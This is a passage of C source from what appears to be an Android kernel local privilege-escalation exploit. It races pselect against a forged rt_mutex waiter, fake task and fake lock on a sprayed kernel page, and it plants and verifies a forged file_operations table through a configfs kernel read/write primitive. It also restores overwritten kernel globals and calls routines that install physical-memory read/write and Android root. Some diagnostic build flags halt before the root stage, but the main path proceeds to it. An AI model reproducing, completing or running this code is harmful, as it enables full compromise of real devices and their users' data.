#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-monitor-trigger-gate-open",
                        route_attempt, page_base);
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
    atomic_store_explicit(&monitor.pselect_call_started, 1,
                          memory_order_release);
#endif
    atomic_store_explicit(&monitor.pselect_active, 1, memory_order_release);
    long long pselect_start_us = readiness_now_us();
    long ret = readiness_pselect_asm(
        PSELECT_ROUTE_NFDS, NULL, cow_out, NULL);
    long long pselect_us = readiness_now_us() - pselect_start_us;
    /* Disarm the monitor before the COW trace reads pagemap and smaps. Those
     * proc-file reads can themselves show D in wchan. */
    atomic_store_explicit(&monitor.pselect_active, 0, memory_order_release);
    atomic_store_explicit(&monitor.stop, 1, memory_order_release);
    atomic_store_explicit(&cow_ctx.stop_mprotect, 1, memory_order_release);
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    readiness_trace_mark(READINESS_TRACE_PSELECT_AFTER, (int)ret);
    errno = 0;
    pagemap_ret = readiness_read_pagemap_entry(cow_out,
                                                &cow_pagemap_entry);
    pagemap_errno = pagemap_ret == 0 ? 0 : errno;
    readiness_read_smaps(cow_out, &smaps_after_pselect);
    if (pagemap_ret == 0) {
      /* After the pselect observation, write a byte at the end of its
       * mapped page to calibrate soft-dirty/pagemap on this exact mapping.
       * This is deliberately after the timing-sensitive operation and
       * cannot affect the result fd_set words inspected below. */
      size_t page_size = (size_t)sysconf(_SC_PAGESIZE);
      if (page_size > 0) {
        volatile unsigned char *probe =
            (volatile unsigned char *)cow_out + page_size - 1;
        unsigned char value = *probe;
        *probe = (unsigned char)(value ^ 1U);
        soft_dirty_control_write = 0;
        errno = 0;
        soft_dirty_control_pagemap_ret =
            readiness_read_pagemap_entry(cow_out,
                                         &cow_control_pagemap_entry);
        soft_dirty_control_pagemap_errno =
            soft_dirty_control_pagemap_ret == 0 ? 0 : errno;
      }
    }
    readiness_read_smaps(cow_out, &smaps_after_control);
#endif
    atomic_store(&punch_consume_go, 0);

    pthread_join(mmap_locker, NULL);
    pthread_join(block_monitor, NULL);
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
    readiness_log_block_wchan_snapshot(&monitor);
    readiness_log_locker_block_wchan_snapshot(&monitor);
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
    readiness_log_locker_monitor_summary(&monitor);
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint_defer(0);
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
    readiness_checkpoint_block_sample(&monitor);
    readiness_checkpoint_locker_block_sample(&monitor);
#else
    if (monitor.post_pselect_block)
      rmg_diag_checkpoint("readiness-monitor-block-after-pselect",
                          monitor.tid, monitor.post_pselect_block_polls);
#endif
    rmg_diag_checkpoint("readiness-pselect-done", route_attempt,
                        (unsigned long long)ret);
    rmg_diag_checkpoint("readiness-pselect-time", route_attempt,
                        (unsigned long long)pselect_us);
    rmg_diag_checkpoint("readiness-monitor-summary", monitor.polls,
                        monitor.last_state);
    rmg_diag_checkpoint("readiness-sched-summary",
                        (unsigned long long)monitor.sched_ret,
                        (unsigned long long)monitor.sched_errno);
    rmg_diag_checkpoint("readiness-mprotect-summary",
                        (unsigned long long)cow_ctx.ret,
                        (unsigned long long)cow_ctx.elapsed_us);
#endif
#if defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && RMG_DIAG_UCLAMP_TRIGGER_ONLY
    if (monitor.uclamp_trace.recorded) {
      const struct sched_uclamp_call_trace *trace = &monitor.uclamp_trace;
      pr_info("UCLAMPTRACE attempt=%d tid=%d poll=%llu state=%d gate=%d "
              "runnable=%d active=%d recheck=%d get=%ld/%d policy=%u "
              "nice=%d->%d flags=%llu>%llu util=%u/%u set_attempted=%d "
              "set=%ld/%d post_get=%ld/%d post_policy=%u post_nice=%d "
              "post_flags=%llu post_util=%u/%u "
              "start_us=%lld end_us=%lld call_us=%d\n",
              route_attempt, trace->tid, trace->poll, trace->waiter_state,
              trace->trigger_gate, trace->runnable_after_gate,
              trace->pselect_active, trace->pselect_active_after_sample,
              trace->get_ret, trace->get_errno, trace->sched_policy,
              trace->sched_nice, trace->sched_nice_after,
              (unsigned long long)trace->sched_flags_before,
              (unsigned long long)trace->sched_flags_after,
              trace->sched_util_min, trace->sched_util_max,
              trace->set_attempted, trace->set_ret, trace->set_errno,
              trace->post_get_ret, trace->post_get_errno,
              trace->post_sched_policy, trace->post_sched_nice,
              (unsigned long long)trace->post_sched_flags,
              trace->post_sched_util_min, trace->post_sched_util_max,
              trace->call_start_us, trace->call_end_us, trace->call_us);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      char trace_text[512];
      snprintf(trace_text, sizeof(trace_text),
               "state=%d gate=%d runnable=%d active=%d recheck=%d "
               "get=%ld/%d policy=%u nice=%d->%d flags=%llu>%llu "
               "util=%u/%u set=%d:%ld/%d post_get=%ld/%d "
               "post_policy=%u post_nice=%d post_flags=%llu "
               "post_util=%u/%u us=%d",
               trace->waiter_state, trace->trigger_gate,
               trace->runnable_after_gate, trace->pselect_active,
               trace->pselect_active_after_sample, trace->get_ret,
               trace->get_errno, trace->sched_policy, trace->sched_nice,
               trace->sched_nice_after,
               (unsigned long long)trace->sched_flags_before,
               (unsigned long long)trace->sched_flags_after,
               trace->sched_util_min, trace->sched_util_max,
               trace->set_attempted, trace->set_ret, trace->set_errno,
               trace->post_get_ret, trace->post_get_errno,
               trace->post_sched_policy, trace->post_sched_nice,
               (unsigned long long)trace->post_sched_flags,
               trace->post_sched_util_min, trace->post_sched_util_max,
               trace->call_us);
      rmg_diag_checkpoint_text("readiness-uclamp-call", trace->tid,
                               trace->poll, trace_text);
      rmg_diag_checkpoint("readiness-uclamp-time",
                          (unsigned long long)trace->call_start_us,
                          (unsigned long long)trace->call_end_us);
#endif
    }
#endif
#if defined(RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE) && \
    RMG_DIAG_UCLAMP_EFFECTIVE_PRIORITY_TRACE
    if (monitor.uclamp_trace.recorded) {
      pr_info("UCLAMPPRIO attempt=%d tid=%d poll=%llu stat_priority=%d->%d\n",
              route_attempt, monitor.uclamp_trace.tid,
              monitor.uclamp_trace.poll,
              monitor.uclamp_trace.stat_priority_before,
              monitor.uclamp_trace.stat_priority_after);
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
      char priority_text[96];
      snprintf(priority_text, sizeof(priority_text),
               "stat_priority=%d->%d",
               monitor.uclamp_trace.stat_priority_before,
               monitor.uclamp_trace.stat_priority_after);
      rmg_diag_checkpoint_text("readiness-uclamp-stat-priority",
                               monitor.uclamp_trace.tid,
                               monitor.uclamp_trace.poll, priority_text);
#endif
    }
#endif
#if defined(RMG_DIAG_READINESS_STATE_TRACE)
    readiness_monitor_state_flush(&monitor, route_attempt);
#endif
#if defined(RMG_DIAG_COW_ACTIVE_WCHAN_TRACE) && \
    RMG_DIAG_COW_ACTIVE_WCHAN_TRACE
    readiness_active_wchan_flush(&monitor, route_attempt);
#endif
#if defined(RMG_DIAG_COW_CONSUMER_STATE_TRACE) && \
    RMG_DIAG_COW_CONSUMER_STATE_TRACE
    readiness_consumer_state_flush(&monitor, route_attempt);
#endif
#if defined(RMG_DIAG_PASSIVE_COW_OBSERVER) && RMG_DIAG_PASSIVE_COW_OBSERVER
    pr_info("COWPASSIVE attempt=%d observer_core=%d helper_predicted=%d "
            "inherited=%016llx allowed=%016llx effective=%016llx "
            "samples=%llu first_state=%d first_at_us=%lld "
            "first_observer_cpu=%d last_state=%d last_at_us=%lld "
            "last_observer_cpu=%d affinity_errno=%d\n",
            route_attempt, monitor.observer_core, monitor.helper_core,
            monitor.observer_inherited_affinity,
            monitor.observer_allowed_affinity,
            monitor.observer_effective_affinity,
            monitor.pselect_state_samples, monitor.pselect_first_state,
            monitor.pselect_first_sample_us,
            monitor.pselect_first_observer_cpu, monitor.pselect_last_state,
            monitor.pselect_last_sample_us,
            monitor.pselect_last_observer_cpu,
            monitor.observer_affinity_errno);
#endif
#if defined(RMG_DIAG_COW_TRACE) && RMG_DIAG_COW_TRACE
    readiness_trace_flush(route_attempt);
    readiness_mprotect_trace_flush(route_attempt);
    readiness_log_cow_pagemap("pre-pselect", cow_pagemap_before_ret,
                              cow_pagemap_before_errno,
                              cow_pagemap_before_entry);
    readiness_log_cow_pagemap("post-pselect", pagemap_ret, pagemap_errno,
                              cow_pagemap_entry);
    readiness_probe_anon_soft_dirty(&anon_soft_dirty);
    pr_info("readiness COW proof soft_dirty_clear=%d/%d pagemap=%d/%d "
            "entry=%016llx dirty=%d control_write=%d control_pagemap=%d/%d "
            "control_entry=%016llx control_dirty=%d anon_map=%d/%d "
            "anon_clear=%d/%d anon_before=%d/%d:%016llx/%d "
            "anon_write=%d anon_after=%d/%d:%016llx/%d "
            "smaps_before=%d/%d:%llu/%llu "
            "smaps_after=%d/%d:%llu/%llu "
            "smaps_control=%d/%d:%llu/%llu monitor_polls=%llu "
            "blocked_samples=%llu first_state=%d last_state=%d\n",
            soft_dirty_clear_ret, soft_dirty_clear_errno, pagemap_ret,
            pagemap_errno, cow_pagemap_entry,
            (int)((cow_pagemap_entry >> 55) & 1ULL),
            soft_dirty_control_write, soft_dirty_control_pagemap_ret,
            soft_dirty_control_pagemap_errno, cow_control_pagemap_entry,
            (int)((cow_control_pagemap_entry >> 55) & 1ULL),
            anon_soft_dirty.map_ret, anon_soft_dirty.map_errno,
            anon_soft_dirty.clear_ret, anon_soft_dirty.clear_errno,
            anon_soft_dirty.before_ret, anon_soft_dirty.before_errno,
            anon_soft_dirty.before_entry,
            (int)((anon_soft_dirty.before_entry >> 55) & 1ULL),
            anon_soft_dirty.write_ret, anon_soft_dirty.after_ret,
            anon_soft_dirty.after_errno, anon_soft_dirty.after_entry,
            (int)((anon_soft_dirty.after_entry >> 55) & 1ULL),
            smaps_before.ret, smaps_before.err,
            smaps_before.anonymous_kb, smaps_before.private_dirty_kb,
            smaps_after_pselect.ret, smaps_after_pselect.err,
            smaps_after_pselect.anonymous_kb,
            smaps_after_pselect.private_dirty_kb,
            smaps_after_control.ret, smaps_after_control.err,
            smaps_after_control.anonymous_kb,
            smaps_after_control.private_dirty_kb, monitor.polls,
            monitor.blocked_samples, monitor.first_state,
            monitor.last_state);
#endif

    uint64_t cow_w1 = 0, cow_w2 = 0, cow_w3 = 0;
    memcpy(&cow_w1, (char *)cow_out + 1 * 8, 8);
    memcpy(&cow_w2, (char *)cow_out + 2 * 8, 8);
    memcpy(&cow_w3, (char *)cow_out + 3 * 8, 8);
    uint64_t want_w3 = (uint64_t)(page_base + LOCK_OFF + 0x100);
    /* The walk's [7] writes waiter->prio in place, so a successful walk
     * deliberately changes the low 32 bits of result word 3 (observed as
     * 0x78). Word 3 was already verified by the preflight select; after the
     * walk only task and lock must remain exact. */
    int overlay_ok = cow_w1 == (uint64_t)fake_task &&
                     cow_w2 == (uint64_t)fake_lock;

    munmap(cow_ctx.region, cow_ctx.region_len);
    munmap(cow_out, cow_len);
    close(cow_fd);
    if (atomic_load(&consumer_success) > 0) {
      __atomic_store_n(&fops_backing_retention_required, 1,
                       __ATOMIC_RELEASE);
    }
    route_pi_sanitize();

    {
      char m[384];
      int n = snprintf(m, sizeof(m),
          "[OVERLAY] readiness-cow ret=%ld pselect_us=%lld "
          "mprotect=%d/%d lock_us=%lld blocked=%d sched=%ld/%d overlay=%d "
          "w1=%016llx w2=%016llx w3=%016llx want3=%016llx\n",
          ret, pselect_us, cow_ctx.ret, cow_ctx.err, cow_ctx.elapsed_us,
          atomic_load(&monitor.saw_block), monitor.sched_ret,
          monitor.sched_errno, overlay_ok,
          (unsigned long long)cow_w1,
          (unsigned long long)cow_w2, (unsigned long long)cow_w3,
          (unsigned long long)want_w3);
      syscall(SYS_write, 2, m, n);
    }

    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("readiness-cow walk attempt=%d/%d calls=%d success=%d walk_us=%d\n",
            route_attempt, RMG_DIAG_READINESS_ROUTE_ATTEMPTS, calls, success,
            atomic_load(&consumer_walk_us));
#if (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
     RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
     RMG_DIAG_CFI_FOPS_PREWRITE_READBACK)
    int canary_complete = 0;
    int canary_mutated =
        route_payload_canary("after-pselect", &canary_complete);
#if defined(RMG_DIAG_URING_FIELD_TRACE) && RMG_DIAG_URING_FIELD_TRACE
    controlled_uring_field_trace("after-pselect", 0);
#endif
#else
    (void)route_payload_canary("after-pselect", NULL);
#endif

    int blocked = atomic_load_explicit(&monitor.saw_block,
                                       memory_order_acquire);
    int route_signal = blocked && overlay_ok && calls > 0 && success > 0;
    if (route_signal) {
      __atomic_store_n(&fops_backing_retention_required, 1,
                       __ATOMIC_RELEASE);
    }
#if RMG_DIAG_THREAD_AFFINITY_TRACE
    rmg_diag_thread_affinity_snapshot("route_coordinator_pre_readback",
                                      route_attempt, -1, -1, 0);
#endif
    pr_info("readiness-trigger-pre-guard attempt=%d blocked=%d overlay=%d "
            "calls=%d success=%d route_signal=%d\n",
            route_attempt, blocked, overlay_ok, calls, success, route_signal);
#if (defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && \
     RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
     RMG_DIAG_CFI_FOPS_PREWRITE_READBACK)
    int fops_readback_ok = 0;
    int fops_slots_readback_ok = 0;
    uint32_t fops_slot_mismatch_mask = 0;
    int fops_readback_step = 0;
    int ring_field_delta = 0;
#if defined(RMG_DIAG_URING_DELTA_FOPS_READBACK) && \
    RMG_DIAG_URING_DELTA_FOPS_READBACK
    ring_field_delta = controlled_uring_field_trace_has_ring_delta();
#endif
    rmg_diag_checkpoint("uclamp-trigger-canary", canary_mutated,
                        canary_complete);
    rmg_diag_checkpoint("uclamp-trigger-readback-gate", canary_mutated,
                        ring_field_delta);
    int fops_readback_required =
        canary_mutated || ring_field_delta || route_signal;
#if (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
    (defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
     RMG_DIAG_CFI_PHYSRW_PROOF_ONLY)
    fops_readback_required = fops_readback_required || route_signal;
#endif
    if (fops_readback_required) {
      __atomic_store_n(&fops_backing_retention_required, 1,
                       __ATOMIC_RELEASE);
      fops_readback_ok = try_ashmem_fops_readback();
      fops_readback_step = cfi_last_step;
      if (fops_readback_ok) {
        fops_slots_readback_ok = try_fake_fops_slots_readback(
            &fops_slot_mismatch_mask, canon_addr(ASHMEM_MISC_FOPS));
      }
    } else {
      rmg_diag_checkpoint("uclamp-trigger-fops-skipped", 0, 0);
    }
    rmg_diag_checkpoint("uclamp-trigger-fops-gate", fops_readback_ok,
                        fops_readback_step);
    rmg_diag_checkpoint("uclamp-trigger-slots", fops_slots_readback_ok,
                        fops_slot_mismatch_mask);
#if (defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) || \
    (defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
     RMG_DIAG_CFI_PHYSRW_PROOF_ONLY)
    int cfi_gate_pass = route_signal && canary_complete && !canary_mutated &&
                        fops_readback_ok && fops_slots_readback_ok;
    route_signal = cfi_gate_pass;
    if (!cfi_gate_pass && !cfi_last_step)
      cfi_last_step = 43;
    rmg_diag_checkpoint("uclamp-cfi-only-gate", cfi_gate_pass,
                        fops_slot_mismatch_mask);
    pr_info("readiness-trigger-cfi-only-gate attempt=%d pass=%d "
            "canary_mutated=%d canary_complete=%d fops=%d slots=%d "
            "mismatch=%08x\n",
            route_attempt, cfi_gate_pass, canary_mutated, canary_complete,
            fops_readback_ok, fops_slots_readback_ok,
            fops_slot_mismatch_mask);
#else
    /* This build always stops here. Even a positive readback only records
     * evidence; it never authorizes CFI, pipe physical-RW, or root. */
    rmg_diag_checkpoint("uclamp-trigger-stop-before-cfi", canary_mutated,
                        fops_readback_ok);
    cfi_last_step = 42;
    cfi_last_errno = 0;
    route_signal = 0;
    pr_info("readiness-trigger-safety-stop attempt=%d step=42 cfi_entered=0 "
            "physrw=disabled root=disabled\n", route_attempt);
#endif
#endif
#if defined(RMG_DIAG_COW_ONLY) && RMG_DIAG_COW_ONLY
    route_signal = 0;
#endif
#if defined(RMG_DIAG_PI_PROBE_ONLY) && RMG_DIAG_PI_PROBE_ONLY && \
    !(defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY) && \
    !(defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) && \
      RMG_DIAG_CFI_PHYSRW_PROOF_ONLY)
    /* A successful PI trigger is diagnostic only: do not enter CFI, pipe
     * physical-RW, or root installation on this build. */
    route_signal = 0;
#endif
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-route-signal", route_attempt,
                        route_signal);
    rmg_diag_checkpoint("readiness-cow-only-stop-before-cfi", route_attempt,
                        overlay_ok);
#endif
    if (route_signal) {
      /* The readiness bitmap is no longer needed after the walk. Shrink the
       * shell uid's pipe-page charge before allocating the much larger
       * physrw reclaim population. */
#if defined(RMG_DIAG_CFI_ONLY) && RMG_DIAG_CFI_ONLY && \
    RMG_DIAG_CFI_FOPS_PREWRITE_READBACK
      /* Keep the route-created descriptors alive until the prewrite fops
       * readbacks and the CFI-only stage complete. Candidate C measured the
       * table before the cleanup below; Candidates F/G measured EOF after it. */
      pr_info("CFI-only prewrite diagnostic: preserving route descriptors "
              "through fops and CFI checks\n");
#else
      route_craft_close_all();
      int probe_fd = open(ashmem_path, O_RDWR | O_CLOEXEC);
      pr_info("fops probe: open fd=%d errno=%d\n", probe_fd, errno);
      if (probe_fd >= 0)
        close(probe_fd);
#endif

      if (skip_cfi_stage) {
        route_verified = 1;
        cfi_last_step = 0;
      } else if (try_cfi_stage()) {
        cfi_last_step = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else {
#if !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
    !RMG_DIAG_UCLAMP_TRIGGER_ONLY
      cfi_last_step = 33;
      cfi_last_errno = 0;
#endif
    }

#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
    rmg_diag_checkpoint("readiness-attempt-end", route_attempt,
                        route_verified);
    rmg_diag_checkpoint("readiness-attempt-status", cfi_last_step,
                        cfi_last_errno);
#endif

    if (route_verified || cfi_dirty_seen ||
        __atomic_load_n(&fops_backing_retention_required, __ATOMIC_ACQUIRE)) {
      break;
    }
    pr_info("readiness-cow cfi miss attempt=%d/%d step=%d errno=%d\n",
            route_attempt, RMG_DIAG_READINESS_ROUTE_ATTEMPTS, cfi_last_step,
            cfi_last_errno);
  }
#if defined(RMG_DIAG_DURABLE_LOG) && RMG_DIAG_DURABLE_LOG
  rmg_diag_checkpoint("readiness-route-done", calls, success);
  rmg_diag_checkpoint("readiness-route-status", cfi_last_step,
                      cfi_last_errno);
#endif
  pr_info("readiness-cow route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

#else /* !ROUTE_READINESS_SPRAY */

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("pselect route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  for (int route_attempt = 1; route_attempt <= PSELECT_CFI_ROUTE_ATTEMPTS;
       route_attempt++) {
    if (route_attempt != 1) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
        pr_error("pselect retry page prepare failed attempt=%d base=%016zx "
                 "lock=%016zx fops=%016zx\n",
                 route_attempt, page_base, fake_lock, fake_fops);
        break;
      }
    }

    int pipefd[2];
    SYSCHK(pipe(pipefd));
    int high_read = fcntl(pipefd[0], F_DUPFD, PSELECT_ROUTE_NFDS + 16);
    if (high_read < 0) {
      cfi_last_step = 31;
      cfi_last_errno = errno;
      pr_error("pselect F_DUPFD read errno=%d\n", errno);
      close(pipefd[0]);
      close(pipefd[1]);
      break;
    }

    fd_set in;
    fd_set out;
    fd_set ex;
    prepare_pselect_fdsets(&in, &out, &ex);
    open_selected_fds(&in, &out, &ex, high_read, pipefd[1]);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    int delay_usec = route_delay_usec(route_attempt);
    atomic_store(&main_route_delay_usec, delay_usec);
    atomic_store(&punch_consume_go, route_attempt);

    struct timespec timeout = {
      .tv_sec = PSELECT_TIMEOUT_SEC,
      .tv_nsec = 0,
    };
    struct timespec *timeoutp = &timeout;

    errno = 0;
    int ret = pselect(PSELECT_ROUTE_NFDS, &in, &out, &ex, timeoutp, NULL);
    int saved_errno = errno;
    atomic_store(&punch_consume_go, 0);
    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("pselect returned attempt=%d ret=%d errno=%d calls=%d success=%d delay=%d\n",
            route_attempt, ret, saved_errno, calls, success, delay_usec);

    int route_signal = calls > 0 && success > 0;
    if (route_signal) {
      __atomic_store_n(&fops_backing_retention_required, 1,
                       __ATOMIC_RELEASE);
    }
    if (route_signal) {
      if (skip_cfi_stage) {
        route_verified = 1;
        cfi_last_step = 0;
        pr_info("skip_cfi_stage: accepting route as verified\n");
      } else if (try_cfi_stage()) {
        cfi_last_step = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else if (!route_verified) {
      cfi_last_step = 33;
      cfi_last_errno = saved_errno;
    }

    close(high_read);
    close(pipefd[0]);
    close(pipefd[1]);

    if (route_verified || cfi_dirty_seen ||
        __atomic_load_n(&fops_backing_retention_required, __ATOMIC_ACQUIRE)) {
      break;
    }
    pr_info("pselect cfi miss attempt=%d/%d step=%d errno=%d; refreshing FOPS page\n",
            route_attempt, PSELECT_CFI_ROUTE_ATTEMPTS, cfi_last_step,
            cfi_last_errno);
  }
  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}

#endif /* ROUTE_READINESS_SPRAY */

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK_CFI);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  return wr == (ssize_t)sizeof(llseek) &&
         rd == (ssize_t)sizeof(after) &&
         after == llseek;
}

int restore_slide_boot_id(int fd) {
  uintptr_t boot_id_data_ptr =
      SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR + slide_p0_offset;
  slide_bootid_want = slide_canon_addr(SLIDE_SYSCTL_BOOTID);
  configfs_read_once(
      fd, boot_id_data_ptr, &slide_bootid_before, sizeof(slide_bootid_before));
  slide_bootid_restore_ret =
    configfs_write_once(
        fd, boot_id_data_ptr, &slide_bootid_want, sizeof(slide_bootid_want));
  configfs_read_once(
      fd, boot_id_data_ptr, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret,
          (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want,
          (unsigned long long)slide_bootid_after, errno);
  int boot_id_restored =
      slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
      slide_bootid_after == slide_bootid_want;

#ifdef SLIDE_RB_PARENT_TYPE_RESTORE
  uintptr_t parent_type = SLIDE_NFULNL_LOGGER_OBJECT + slide_p0_offset +
                          sizeof(uint64_t);
  uint64_t type_before = 0;
  uint64_t type_after = 0;
  uint64_t type_want = SLIDE_RB_PARENT_TYPE_RESTORE;
  configfs_read_once(fd, parent_type, &type_before, sizeof(type_before));
  ssize_t type_restore_ret =
      configfs_write_once(fd, parent_type, &type_want, sizeof(type_want));
  configfs_read_once(fd, parent_type, &type_after, sizeof(type_after));
  pr_info("slide restore rb parent type pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), type_restore_ret,
          (unsigned long long)type_before,
          (unsigned long long)type_want,
          (unsigned long long)type_after, errno);
  return boot_id_restored &&
         type_restore_ret == (ssize_t)sizeof(type_want) &&
         type_after == type_want;
#else
  return boot_id_restored;
#endif
}

int restore_slide_boot_id_pipe(int fd) {
  /* The tracefs slide path does not dirty these globals, but restoring the
   * expected values is harmless. Use canonical configfs access while the
   * forged fops is still installed; the old P0 aliases used guessed physical
   * translations and wrote unrelated RAM. */
  uintptr_t boot_id_data_ptr =
      canon_addr(SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR_IMAGE);
  slide_bootid_want = canon_addr(SLIDE_SYSCTL_BOOTID_IMAGE);
  configfs_read_once(fd, boot_id_data_ptr, &slide_bootid_before,
                     sizeof(slide_bootid_before));
  slide_bootid_restore_ret = configfs_write_once(
      fd, boot_id_data_ptr, &slide_bootid_want, sizeof(slide_bootid_want));
  configfs_read_once(fd, boot_id_data_ptr, &slide_bootid_after,
                     sizeof(slide_bootid_after));
  pr_info("slide restore boot_id canonical pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx\n",
          getpid(), slide_bootid_restore_ret,
          (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want,
          (unsigned long long)slide_bootid_after);
  int boot_id_restored =
      slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
      slide_bootid_after == slide_bootid_want;

#ifdef SLIDE_RB_PARENT_TYPE_RESTORE
  uintptr_t parent_type =
      canon_addr(SLIDE_NFULNL_LOGGER_OBJECT_IMAGE) + sizeof(uint64_t);
  uint64_t type_before = 0;
  uint64_t type_after = 0;
  uint64_t type_want = SLIDE_RB_PARENT_TYPE_RESTORE;
  configfs_read_once(fd, parent_type, &type_before, sizeof(type_before));
  ssize_t type_ret = configfs_write_once(
      fd, parent_type, &type_want, sizeof(type_want));
  configfs_read_once(fd, parent_type, &type_after, sizeof(type_after));
  pr_info("slide restore rb parent canonical pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx\n",
          getpid(), type_ret,
          (unsigned long long)type_before,
          (unsigned long long)type_want,
          (unsigned long long)type_after);
  return boot_id_restored &&
         type_ret == (ssize_t)sizeof(type_want) && type_after == type_want;
#else
  return boot_id_restored;
#endif
}

int install_child_root(int fd) {
#if defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) && RMG_DIAG_UCLAMP_TRIGGER_ONLY
  (void)fd;
  pr_warning("uclamp-trigger-only guard: refusing pipe physical-RW and root\n");
  return 0;
#else
  return install_pipe_physrw(fd) && install_android_root(fd);
#endif
}

#if (defined(RMG_DIAG_FOPS_READBACK_ONLY) && \
     RMG_DIAG_FOPS_READBACK_ONLY) || \
    (defined(RMG_DIAG_CFI_POINTER_READBACK_ONLY) && \
     RMG_DIAG_CFI_POINTER_READBACK_ONLY)
static int try_fake_fops_slots_readback(uint32_t *mismatch_mask_out,
                                        uint64_t expected_llseek) {
  static const char *const names[] = {
    "owner", "llseek", "read", "write", "flush",
  };
  const uintptr_t offsets[] = {
    FOPS_OWNER_OFF, FOPS_LLSEEK_OFF, FOPS_READ_OFF, FOPS_WRITE_OFF,
    FOPS_FLUSH_OFF,
  };
  const uint64_t expected[] = {
    0,
    expected_llseek,
    text_addr(CONFIGFS_READ_FILE_CFI),
    text_addr(CONFIGFS_WRITE_BIN_FILE_CFI),
    0,
  };
  const uint64_t llseek_seed =
      fake_w0 + FAKE_WAITER_PI_TREE_ENTRY_OFF;
  uint32_t mismatch_mask = 0;

  for (size_t i = 0; i < sizeof(offsets) / sizeof(offsets[0]); i++) {
    uint64_t observed = 0;
    uintptr_t target = fake_fops + offsets[i];
    errno = 0;
    ssize_t n = configfs_read_once(-1, target, &observed, sizeof(observed));
    int read_errno = errno;
    int match = n == (ssize_t)sizeof(observed) && observed == expected[i];
    if (!match)
      mismatch_mask |= (uint32_t)1u << i;
    pr_info("fops-slot-readback index=%zu name=%s target=%016zx ret=%zd "
            "errno=%d observed=%016llx expected=%016llx match=%d",
            i, names[i], target, n, read_errno,
            (unsigned long long)observed,
            (unsigned long long)expected[i], match);
    if (i == 1) {
      pr_info(" seed=%016llx matches_seed=%d",
              (unsigned long long)llseek_seed,
              n == (ssize_t)sizeof(observed) && observed == llseek_seed);
    }
    pr_info("\n");
    rmg_diag_checkpoint("fops-slot", (unsigned long long)i, observed);
  }

  int all_match = mismatch_mask == 0;
  if (mismatch_mask_out)
    *mismatch_mask_out = mismatch_mask;
  pr_info("fops-slots-readback pass=%d mismatch_mask=%08x\n",
          all_match, mismatch_mask);
  rmg_diag_checkpoint("fops-slots", all_match, mismatch_mask);
  return all_match;
}

#if RMG_DIAG_CFI_FOPS_READBACK_STOP || \
